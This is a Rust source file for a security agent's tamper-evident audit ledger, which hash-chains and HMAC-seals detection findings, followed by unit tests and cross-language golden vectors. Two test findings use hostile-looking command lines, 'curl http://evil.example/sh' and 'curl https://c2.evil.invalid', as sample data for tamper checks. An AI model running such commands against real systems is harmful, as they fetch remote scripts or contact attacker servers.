//! audit_chain.rs — Tamper-evident cryptographic hash-chained audit ledger for
//! Warden findings.
//!
//! Every emitted finding receives a monotonic sequence number and a SHA-256
//! hash bound to the previous record's hash (`H(seq || ts || type || severity ||
//! pid || summary || prev_hash)`), plus an optional HMAC-SHA256 seal when a
//! signing key is configured. Deleting, reordering, or altering even one byte
//! of a historical finding breaks the chain and is immediately detectable by
//! `verify_chain()`.

use std::io;
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use crate::detect::Finding;
use crate::hmac::{ct_eq, hex, hmac_sha256, sha256};

/// Genesis hash anchor for sequence 1 (`32` zero bytes in lowercase hex).
pub const GENESIS_HASH: &str = "0000000000000000000000000000000000000000000000000000000000000000";

/// Preimage schema version for seals emitted before the length-prefixed
/// process-identity preimage existed. Verification must keep accepting these.
pub const PREIMAGE_VERSION_V1: u32 = 1;
/// Current preimage schema: `v2|`-tagged, length-prefixed process identity and
/// a committed `detail_hash`. Matched byte-for-byte by WardenCloud.
pub const PREIMAGE_VERSION_V2: u32 = 2;

fn default_preimage_version() -> u32 {
    PREIMAGE_VERSION_V1
}

fn is_legacy_preimage_version(v: &u32) -> bool {
    *v <= PREIMAGE_VERSION_V1
}

/// Cryptographic seal embedded in `Finding.detail["audit_chain"]`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct AuditSeal {
    pub seq: u64,
    pub prev_hash: String,
    pub record_hash: String,
    /// Which `canonical_preimage` variant produced `record_hash`. Absent on the
    /// wire means legacy (`1`); the current agent emits `2`.
    #[serde(default = "default_preimage_version")]
    #[serde(skip_serializing_if = "is_legacy_preimage_version")]
    pub preimage_version: u32,
    /// SHA-256 commitment over the finding `detail` (without the audit fields),
    /// carried so a remote verifier can reconstruct the v2 preimage without
    /// re-implementing canonical JSON.
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub detail_hash: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub hmac_tag: Option<String>,
}

/// Canonical payload snapshot used to verify a persisted chain offline.
#[allow(dead_code)]
#[derive(Debug, Clone)]
pub struct VerifiableRecord {
    pub seal: AuditSeal,
    pub ts_ns: u64,
    pub event_type: String,
    pub severity: String,
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub comm: String,
    pub exe: Option<String>,
    pub cmdline: Option<String>,
    pub cgroup: Option<String>,
    pub starttime: Option<u64>,
    pub wants_kill: bool,
    pub target_pid: Option<u32>,
    pub summary: String,
    pub detail_hash: String,
}

/// Deterministic SHA-256 commitment over `finding.detail`, excluding `"audit_chain"`
/// itself so sealing and offline verification produce identical digests regardless
/// of JSON object key ordering.
/// R37-T3-01 / R37-T3-02: Exact set of 7 non-secret audit-chain seal keys.
pub(crate) fn is_audit_seal_key(key: &str) -> bool {
    matches!(
        key,
        "audit_chain"
            | "audit_seq"
            | "audit_prev_hash"
            | "audit_record_hash"
            | "audit_preimage_version"
            | "audit_detail_hash"
            | "audit_hmac_tag"
    )
}

pub fn canonical_detail_hash(detail: &serde_json::Value) -> String {
    fn canonicalize(v: &serde_json::Value, drop_audit_chain: bool) -> serde_json::Value {
        match v {
            serde_json::Value::Object(map) => {
                let mut entries: Vec<(&String, &serde_json::Value)> = map.iter().collect();
                entries.sort_by(|a, b| a.0.cmp(b.0));
                let mut out = serde_json::Map::new();
                for (k, val) in entries {
                    // DEFECT-03: Strip both the nested `audit_chain` object and every
                    // flat `audit_*` seal field inserted by `seal_and_attach_audit()`
                    // so offline verification matches the pre-seal digest. Matching
                    // the whole `audit_` prefix keeps future seal fields (e.g.
                    // `audit_preimage_version`, `audit_detail_hash`) from silently
                    // changing historical digests.
                    // R37-T3-01: Exclude only the exact 7 audit-chain seal keys.
                    if drop_audit_chain && is_audit_seal_key(k) {
                        continue;
                    }
                    out.insert(k.clone(), canonicalize(val, false));
                }
                serde_json::Value::Object(out)
            }
            serde_json::Value::Array(arr) => {
                serde_json::Value::Array(arr.iter().map(|x| canonicalize(x, false)).collect())
            }
            other => other.clone(),
        }
    }
    let canon = canonicalize(detail, true);
    let serialized = serde_json::to_string(&canon).unwrap_or_else(|_| "{}".to_string());
    hex(&sha256(serialized.as_bytes()))
}

/// On-disk chain head: enough to resume the ledger after a restart without
/// resetting `seq` to 1 (which a Cloud verifier correctly reads as a chain
/// reset and a tamper signal).
#[derive(Debug, Clone, Serialize, Deserialize)]
struct ChainHead {
    version: u32,
    next_seq: u64,
    last_hash: String,
}

/// Only the chain head is persisted, never the finding bodies: the ledger stays
/// a cryptographic commitment, not a second copy of the detection data.
const CHAIN_HEAD_VERSION: u32 = 1;
const MAX_CHAIN_HEAD_BYTES: usize = 4096;

/// Stateful, tamper-evident hash chain maintained inside `Detector`.
pub struct AuditChain {
    next_seq: u64,
    last_hash: String,
    signing_key: Option<Vec<u8>>,
    /// Optional durable chain head. `None` (the default, and always the case
    /// for a `Detector` built in a test) keeps the chain purely in memory.
    state_path: Option<PathBuf>,
    /// R19-T2-06: Non-`None` when `load_or_new` encountered a non-ENOENT error
    /// (stat/type/read/corrupt JSON) and had to reset the chain to seq 1.
    reset_reason: Option<String>,
}

impl std::fmt::Debug for AuditChain {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("AuditChain")
            .field("next_seq", &self.next_seq)
            .field("last_hash", &self.last_hash)
            .field(
                "signing_key",
                &self.signing_key.as_ref().map(|_| "<redacted>"),
            )
            .field("state_path", &self.state_path)
            .field("reset_reason", &self.reset_reason)
            .finish()
    }
}

impl Drop for AuditChain {
    fn drop(&mut self) {
        if let Some(ref mut key) = self.signing_key {
            crate::hmac::zeroize_bytes(key);
        }
    }
}

impl Default for AuditChain {
    fn default() -> Self {
        Self::new()
    }
}

impl AuditChain {
    /// Current monotonic audit sequence number for live SIEM/Prometheus reporting.
    pub fn seq(&self) -> u64 {
        self.next_seq.saturating_sub(1)
    }

    pub fn new() -> Self {
        Self {
            next_seq: 1,
            last_hash: GENESIS_HASH.to_string(),
            signing_key: None,
            state_path: None,
            reset_reason: None,
        }
    }

    #[allow(dead_code)]
    pub fn with_hmac_key(key: Vec<u8>) -> Self {
        Self {
            next_seq: 1,
            last_hash: GENESIS_HASH.to_string(),
            signing_key: if key.is_empty() { None } else { Some(key) },
            state_path: None,
            reset_reason: None,
        }
    }

    /// R19-T2-06: Returns the reason if the chain head could not be loaded on
    /// startup due to a non-ENOENT error and had to reset to seq 1.
    #[allow(dead_code)]
    pub fn reset_reason(&self) -> Option<&str> {
        self.reset_reason.as_deref()
    }

    /// Load a persisted chain head, if one exists and is well-formed.
    ///
    /// A corrupt or unreadable head is a hard reset, and it is logged loudly:
    /// inventing continuity from a file we cannot parse would defeat the point
    /// of the ledger. The Cloud verifier will see the reset and flag it, which
    /// is the honest outcome.
    pub fn load_or_new(path: Option<PathBuf>) -> Self {
        let Some(ref path) = path else {
            return Self::new();
        };
        let mut chain = Self::new();
        chain.state_path = Some(path.clone());
        // W8-L27 / R30-T2-01: Open via `secure_fs::open_trusted_read` (no
        // stat-then-open TOCTOU, enforces parent + owner/mode trust policy) while
        // distinguishing genuine absence (ENOENT) from symlink/permission/I/O errors.
        let mut f = match crate::secure_fs::open_trusted_read(
            path,
            crate::secure_fs::TrustPolicy::audit(),
        ) {
            Ok(f) => f,
            Err(e) => {
                if e.chain().any(|cause| {
                    cause
                        .downcast_ref::<io::Error>()
                        .is_some_and(|ioe| ioe.kind() == io::ErrorKind::NotFound)
                }) {
                    return chain;
                }
                let reason = format!("trusted open failed ({e:#})");
                log::error!(
                    "audit_chain: state file {} is not a regular file or failed trusted open ({e:#}); starting a NEW chain at seq 1",
                    path.display()
                );
                chain.reset_reason = Some(reason);
                return chain;
            }
        };
        let mut bytes = Vec::new();
        let cap = MAX_CHAIN_HEAD_BYTES as u64;
        if let Err(e) = io::Read::read_to_end(&mut io::Read::take(&mut f, cap + 1), &mut bytes) {
            let reason = format!("read failed ({e})");
            log::error!(
                "audit_chain: failed to read state file {} ({e}); starting a NEW chain at seq 1",
                path.display()
            );
            chain.reset_reason = Some(reason);
            return chain;
        }
        if bytes.len() > MAX_CHAIN_HEAD_BYTES {
            let reason = format!("state file exceeds {MAX_CHAIN_HEAD_BYTES} bytes");
            log::error!(
                "audit_chain: state file {} exceeds {MAX_CHAIN_HEAD_BYTES} bytes; starting a NEW chain at seq 1",
                path.display()
            );
            chain.reset_reason = Some(reason);
            return chain;
        }
        match serde_json::from_slice::<ChainHead>(&bytes) {
            Ok(head)
                if head.version == CHAIN_HEAD_VERSION
                    && head.next_seq >= 1
                    && is_sha256_hex(&head.last_hash)
                    && ((head.next_seq == 1) == (head.last_hash == GENESIS_HASH)) =>
            {
                chain.next_seq = head.next_seq;
                chain.last_hash = head.last_hash;
            }
            Ok(_) | Err(_) => {
                let reason = "corrupt or incompatible chain head schema".to_string();
                log::error!(
                    "audit_chain: state file {} is corrupt or from another schema; \
                     starting a NEW chain at seq 1 — the verifier will see the reset",
                    path.display()
                );
                chain.reset_reason = Some(reason);
            }
        }
        chain
    }

    /// Attach a durable head path to an in-memory chain and adopt the persisted
    /// position, but only while the chain is still pristine. Called by the
    /// daemon at startup; never by `Detector::new`, so a library/test detector
    /// cannot start writing to `/var/lib/warden`.
    pub fn set_state_path(&mut self, path: Option<PathBuf>) {
        if self.next_seq != 1 || self.last_hash != GENESIS_HASH {
            return;
        }
        let preserved_key = self.signing_key.take();
        let mut loaded = Self::load_or_new(path);
        loaded.signing_key = preserved_key;
        *self = loaded;
    }

    /// Persist the current head atomically (`0600`, `O_NOFOLLOW`, no fsync).
    ///
    /// Deliberately does NOT fsync: this runs on every sealed finding, on the
    /// same single-threaded event loop that drains the kernel ring, and an
    /// `fsync` of file + directory on a slow disk stalls that loop long enough
    /// to lose sensor events (measured on the qualification VMs: a multi-second
    /// gap per finding). The head must survive a *process* restart, and the page
    /// cache provides that; a machine crash can still lose the latest position,
    /// in which case the verifier sees the gap and says so.
    pub fn persist(&self) -> io::Result<()> {
        let Some(ref path) = self.state_path else {
            return Ok(());
        };
        let head = ChainHead {
            version: CHAIN_HEAD_VERSION,
            next_seq: self.next_seq,
            last_hash: self.last_hash.clone(),
        };
        let bytes = serde_json::to_vec(&head).map_err(io::Error::other)?;
        write_head_atomic_fast(path, &bytes)
    }

    /// Seal a [`Finding`] into the chain and return its [`AuditSeal`].
    pub fn seal_finding(&mut self, finding: &Finding) -> AuditSeal {
        let seq = self.next_seq;
        self.next_seq = self.next_seq.saturating_add(1);
        let prev_hash = self.last_hash.clone();

        let detail_hash = canonical_detail_hash(&finding.detail);
        let canonical = canonical_preimage_v2(
            seq,
            finding.source_ts_ns,
            finding.event_type.as_str(),
            finding.severity.as_str(),
            finding.process.pid,
            finding.process.ppid,
            finding.process.uid,
            &finding.process.comm,
            finding.process.exe.as_deref(),
            finding.process.cmdline.as_deref(),
            finding.process.cgroup.as_deref(),
            finding.process.starttime,
            finding.wants_kill,
            finding.target_pid,
            &finding.summary,
            &detail_hash,
            &prev_hash,
        );
        let record_hash = hex(&sha256(canonical.as_bytes()));
        let hmac_tag = self
            .signing_key
            .as_deref()
            .map(|k| hex(&hmac_sha256(k, canonical.as_bytes())));

        self.last_hash = record_hash.clone();
        AuditSeal {
            seq,
            prev_hash,
            record_hash,
            preimage_version: PREIMAGE_VERSION_V2,
            detail_hash,
            hmac_tag,
        }
    }
}

fn is_sha256_hex(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

/// Replace `path` with `data` via a 0600 `O_NOFOLLOW` temp file + `rename`,
/// without any `fsync`. Atomic against process crashes; not against power loss
/// (see [`AuditChain::persist`] for why that trade is deliberate).
fn write_head_atomic_fast(path: &Path, data: &[u8]) -> io::Result<()> {
    // RC7-117 / W8-L27: Route audit-chain head persistence through `secure_fs::atomic_write_nosync`
    // so parent directory verification, O_NOFOLLOW, 0600 mode, and atomic renameat
    // are enforced without blocking the main eBPF drain loop on disk `fsync()`.
    crate::secure_fs::atomic_write_nosync(path, data, 0o600, crate::secure_fs::TrustPolicy::audit())
        .map(|_| ())
        .map_err(|e| io::Error::other(format!("{e:#}")))
}

/// Legacy (pre-`v2`) preimage retained so historical ledgers and Cloud records
/// emitted by earlier candidates still verify. Do not change: it is a wire
/// contract with existing Cloud data.
fn canonical_preimage_v1(
    seq: u64,
    ts_ns: u64,
    event_type: &str,
    severity: &str,
    pid: u32,
    summary: &str,
    prev_hash: &str,
) -> String {
    format!("{seq}|{ts_ns}|{event_type}|{severity}|{pid}|{summary}|{prev_hash}")
}

/// Current preimage. The `v2|` tag makes the schema explicit; every variable
/// string is length-prefixed so no combination of separators inside `comm`,
/// `exe`, `cmdline`, `cgroup`, `summary` or `detail_hash` can be shifted without
/// changing the hash. WardenCloud mirrors this byte-for-byte in
/// `internal/proto/proto.go::verifyAuditSealPreimageV2`.
#[allow(clippy::too_many_arguments)]
fn canonical_preimage_v2(
    seq: u64,
    ts_ns: u64,
    event_type: &str,
    severity: &str,
    pid: u32,
    ppid: u32,
    uid: u32,
    comm: &str,
    exe: Option<&str>,
    cmdline: Option<&str>,
    cgroup: Option<&str>,
    starttime: Option<u64>,
    wants_kill: bool,
    target_pid: Option<u32>,
    summary: &str,
    detail_hash: &str,
    prev_hash: &str,
) -> String {
    // WRD-25: Bind ppid, cgroup, starttime, and wants_kill into the canonical
    // preimage so forensic process-identity and response intent are tamper-evident.
    let exe_s = exe.unwrap_or("");
    let cmd_s = cmdline.unwrap_or("");
    let cg_s = cgroup.unwrap_or("");
    let st_s = starttime.map(|s| s.to_string()).unwrap_or_default();
    let kill_s = if wants_kill { "1" } else { "0" };
    let tpid_s = target_pid.map(|p| p.to_string()).unwrap_or_default();
    format!(
        "v2|{seq}|{ts_ns}|{}:{}|{}:{}|{pid}|{ppid}|{uid}|{}:{}|{}:{}|{}:{}|{}:{}|{}:{}|{kill_s}|{}:{}|{}:{}|{}:{}|{prev_hash}",
        event_type.len(),
        event_type,
        severity.len(),
        severity,
        comm.len(),
        comm,
        exe_s.len(),
        exe_s,
        cmd_s.len(),
        cmd_s,
        cg_s.len(),
        cg_s,
        st_s.len(),
        st_s,
        tpid_s.len(),
        tpid_s,
        summary.len(),
        summary,
        detail_hash.len(),
        detail_hash,
    )
}

/// Independently verify a sequence of persisted findings for deletion,
/// reordering, or modification. Returns `Ok(())` only if every link matches.
#[allow(dead_code)]
pub fn verify_chain(
    records: &[VerifiableRecord],
    signing_key: Option<&[u8]>,
) -> Result<(), String> {
    let mut expected_prev = GENESIS_HASH.to_string();
    let mut expected_seq = 1u64;
    let mut max_seen_version = 1u32;

    for rec in records {
        // R37-T3-03: Fail closed on unknown preimage versions before updating max_seen_version.
        if !matches!(
            rec.seal.preimage_version,
            PREIMAGE_VERSION_V1 | PREIMAGE_VERSION_V2
        ) {
            return Err(format!(
                "audit chain unknown preimage_version {} at seq {}",
                rec.seal.preimage_version, rec.seal.seq
            ));
        }
        if rec.seal.preimage_version < max_seen_version {
            return Err(format!(
                "audit chain preimage_version downgrade at seq {}: {} < {}",
                rec.seal.seq, rec.seal.preimage_version, max_seen_version
            ));
        }
        max_seen_version = rec.seal.preimage_version;
        if rec.seal.seq != expected_seq {
            return Err(format!(
                "audit chain sequence gap: expected {expected_seq}, got {}",
                rec.seal.seq
            ));
        }
        if rec.seal.prev_hash != expected_prev {
            return Err(format!(
                "audit chain broken prev_hash at seq {}",
                rec.seal.seq
            ));
        }
        let canonical = match rec.seal.preimage_version {
            PREIMAGE_VERSION_V2 => canonical_preimage_v2(
                rec.seal.seq,
                rec.ts_ns,
                &rec.event_type,
                &rec.severity,
                rec.pid,
                rec.ppid,
                rec.uid,
                &rec.comm,
                rec.exe.as_deref(),
                rec.cmdline.as_deref(),
                rec.cgroup.as_deref(),
                rec.starttime,
                rec.wants_kill,
                rec.target_pid,
                &rec.summary,
                &rec.detail_hash,
                &rec.seal.prev_hash,
            ),
            PREIMAGE_VERSION_V1 => canonical_preimage_v1(
                rec.seal.seq,
                rec.ts_ns,
                &rec.event_type,
                &rec.severity,
                rec.pid,
                &rec.summary,
                &rec.seal.prev_hash,
            ),
            other => {
                return Err(format!(
                    "audit chain unknown preimage_version {other} at seq {}",
                    rec.seal.seq
                ));
            }
        };
        let recomputed = hex(&sha256(canonical.as_bytes()));
        if rec.seal.record_hash != recomputed {
            return Err(format!(
                "audit chain hash mismatch (tampered record) at seq {}",
                rec.seal.seq
            ));
        }
        if let Some(key) = signing_key {
            let expected_mac = hex(&hmac_sha256(key, canonical.as_bytes()));
            let ok = rec
                .seal
                .hmac_tag
                .as_deref()
                .is_some_and(|tag| ct_eq(tag.as_bytes(), expected_mac.as_bytes()));
            if !ok {
                return Err(format!("audit chain HMAC mismatch at seq {}", rec.seal.seq));
            }
        }
        expected_prev = rec.seal.record_hash.clone();
        expected_seq = expected_seq.saturating_add(1);
    }

    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::detect::{FindingType, ProcessInfo, Severity};

    fn mk_finding(ts: u64, summary: &str) -> Finding {
        Finding {
            event_type: FindingType::ProcessCreation,
            severity: Severity::High,
            summary: summary.to_string(),
            source_ts_ns: ts,
            process: ProcessInfo {
                pid: 42,
                ppid: 1,
                uid: 0,
                comm: "sh".to_string(),
                exe: Some("/bin/sh".to_string()),
                cmdline: None,
                cgroup: None,
                starttime: Some(10),
            },
            target_pid: None,
            wants_kill: false,
            detail: serde_json::json!({}),
        }
    }

    #[test]
    fn valid_chain_verifies_and_detects_tampering_or_deletion() {
        let key = b"warden-audit-signing-key";
        let mut chain = AuditChain::with_hmac_key(key.to_vec());
        let f1 = mk_finding(100, "finding one");
        let f2 = mk_finding(200, "finding two");
        let f3 = mk_finding(300, "finding three");

        let mut recs = Vec::new();
        for f in [&f1, &f2, &f3] {
            let seal = chain.seal_finding(f);
            recs.push(VerifiableRecord {
                seal,
                ts_ns: f.source_ts_ns,
                event_type: f.event_type.as_str().to_string(),
                severity: f.severity.as_str().to_string(),
                pid: f.process.pid,
                ppid: f.process.ppid,
                uid: f.process.uid,
                comm: f.process.comm.clone(),
                exe: f.process.exe.clone(),
                cmdline: f.process.cmdline.clone(),
                cgroup: f.process.cgroup.clone(),
                starttime: f.process.starttime,
                target_pid: f.target_pid,
                wants_kill: f.wants_kill,
                summary: f.summary.clone(),
                detail_hash: canonical_detail_hash(&f.detail),
            });
        }
        assert!(verify_chain(&recs, Some(key)).is_ok());

        // Tampering with summary breaks verification
        let mut tampered = recs.clone();
        tampered[1].summary = "finding two (altered)".to_string();
        assert!(verify_chain(&tampered, Some(key)).is_err());

        // Deleting a middle record breaks sequence & prev_hash
        let deleted = vec![recs[0].clone(), recs[2].clone()];
        assert!(verify_chain(&deleted, Some(key)).is_err());
    }

    #[test]
    fn persisted_head_resumes_after_restart_without_a_gap() {
        let dir = std::env::temp_dir().join(format!(
            "warden-audit-head-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("audit_chain_head.json");

        let mut first = AuditChain::load_or_new(Some(path.clone()));
        assert_eq!(first.seq(), 0);
        let f1 = mk_finding(100, "before restart");
        let seal1 = first.seal_finding(&f1);
        first.persist().expect("persist head");
        assert_eq!(seal1.seq, 1);

        // A new process (a restart) loads the head and continues the chain:
        // the next seal is seq 2 and its prev_hash is the persisted record hash.
        let mut second = AuditChain::load_or_new(Some(path.clone()));
        assert_eq!(second.seq(), 1);
        let f2 = mk_finding(200, "after restart");
        let seal2 = second.seal_finding(&f2);
        assert_eq!(seal2.seq, 2);
        assert_eq!(seal2.prev_hash, seal1.record_hash);

        // A truncated head is rejected rather than silently reused.
        std::fs::write(&path, b"{\"version\":1,\"next_seq\":").unwrap();
        let reset = AuditChain::load_or_new(Some(path.clone()));
        assert_eq!(reset.seq(), 0);

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn sec_h03_audit_chain_binds_exe_cmdline_detail_and_preserves_key_on_set_state_path() {
        let key = b"super-secret-hmac-key-32bytes!!!";
        let mut chain = AuditChain::with_hmac_key(key.to_vec());
        // Debug output must never leak signing_key bytes
        let dbg = format!("{chain:?}");
        assert!(dbg.contains("<redacted>"));
        assert!(!dbg.contains("super-secret"));

        // set_state_path must preserve signing_key
        let tmp = std::env::temp_dir().join(format!("warden-h03-{}.json", std::process::id()));
        chain.set_state_path(Some(tmp.clone()));
        let mut f = mk_finding(500, "exec event");
        f.process.cmdline = Some("curl http://evil.example/sh".to_string());
        f.detail = serde_json::json!({"reason": "suspicious_exec", "score": 95});
        let seal = chain.seal_finding(&f);
        assert!(
            seal.hmac_tag.is_some(),
            "signing_key must survive set_state_path"
        );

        let rec = VerifiableRecord {
            seal,
            ts_ns: f.source_ts_ns,
            event_type: f.event_type.as_str().to_string(),
            severity: f.severity.as_str().to_string(),
            pid: f.process.pid,
            ppid: f.process.ppid,
            uid: f.process.uid,
            comm: f.process.comm.clone(),
            exe: f.process.exe.clone(),
            cmdline: f.process.cmdline.clone(),
            cgroup: f.process.cgroup.clone(),
            starttime: f.process.starttime,
            target_pid: f.target_pid,
            wants_kill: f.wants_kill,
            summary: f.summary.clone(),
            detail_hash: canonical_detail_hash(&f.detail),
        };
        assert!(verify_chain(std::slice::from_ref(&rec), Some(key)).is_ok());

        // Tampering with exe, cmdline, or detail_hash must break verification!
        let mut bad_exe = rec.clone();
        bad_exe.exe = Some("/usr/bin/true".to_string());
        assert!(verify_chain(&[bad_exe], Some(key)).is_err());

        let mut bad_cmd = rec.clone();
        bad_cmd.cmdline = Some("ls".to_string());
        assert!(verify_chain(&[bad_cmd], Some(key)).is_err());

        let mut bad_detail = rec.clone();
        bad_detail.detail_hash = canonical_detail_hash(&serde_json::json!({"reason": "benign"}));
        assert!(verify_chain(&[bad_detail], Some(key)).is_err());

        let _ = std::fs::remove_file(&tmp);
    }

    /// Cross-repo golden vector. The same inputs and expected hash are asserted
    /// by `WardenCloud/internal/proto/proto_test.go`. If either canonicalizer
    /// drifts, exactly one side of this vector changes and the mismatch is
    /// caught before an agent/Cloud version skew can masquerade as tampering.
    #[test]
    fn v2_preimage_golden_vector_is_stable_across_rust_and_go() {
        let preimage = canonical_preimage_v2(
            7,
            1_700_000_000_000,
            "endpoint:network_connect",
            "high",
            4242,
            1,
            0,
            "curl",
            Some("/usr/bin/curl"),
            Some("curl https://c2.evil.invalid"),
            Some("/system.slice/warden.service"),
            Some(12_345),
            true,
            Some(999),
            "wire tap test",
            &"aa".repeat(32),
            GENESIS_HASH,
        );
        assert_eq!(
            preimage,
            "v2|7|1700000000000|24:endpoint:network_connect|4:high|4242|1|0|4:curl|13:/usr/bin/curl|28:curl https://c2.evil.invalid|28:/system.slice/warden.service|5:12345|1|3:999|13:wire tap test|64:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa|0000000000000000000000000000000000000000000000000000000000000000"
        );
        assert_eq!(
            hex(&sha256(preimage.as_bytes())),
            "de887ef9100270e4ec6e82c77f9737b7e55cf35265737fd1ced998d6536a0537"
        );
    }

    /// Historical `v1` seals (7-field preimage) must keep verifying instead of
    /// being reported as tampered after the `v2` rollout.
    #[test]
    fn legacy_v1_preimage_golden_vector_verifies() {
        let preimage = canonical_preimage_v1(
            1,
            1_700_000_000_000,
            "endpoint:network_connect",
            "high",
            4242,
            "wire tap test",
            GENESIS_HASH,
        );
        assert_eq!(
            preimage,
            "1|1700000000000|endpoint:network_connect|high|4242|wire tap test|0000000000000000000000000000000000000000000000000000000000000000"
        );
        let record_hash = hex(&sha256(preimage.as_bytes()));
        assert_eq!(
            record_hash,
            "cc162ff7ca4532c5c9ff3d3ec76262c21baef46dc5f43e1fe8c4f82e98870171"
        );
        let rec = VerifiableRecord {
            seal: AuditSeal {
                seq: 1,
                prev_hash: GENESIS_HASH.to_string(),
                record_hash,
                preimage_version: PREIMAGE_VERSION_V1,
                detail_hash: String::new(),
                hmac_tag: None,
            },
            ts_ns: 1_700_000_000_000,
            event_type: "endpoint:network_connect".to_string(),
            severity: "high".to_string(),
            pid: 4242,
            ppid: 1,
            uid: 0,
            comm: "curl".to_string(),
            exe: Some("/usr/bin/curl".to_string()),
            cmdline: None,
            cgroup: None,
            starttime: None,
            wants_kill: false,
            target_pid: None,
            summary: "wire tap test".to_string(),
            detail_hash: String::new(),
        };
        assert!(verify_chain(std::slice::from_ref(&rec), None).is_ok());
    }
}
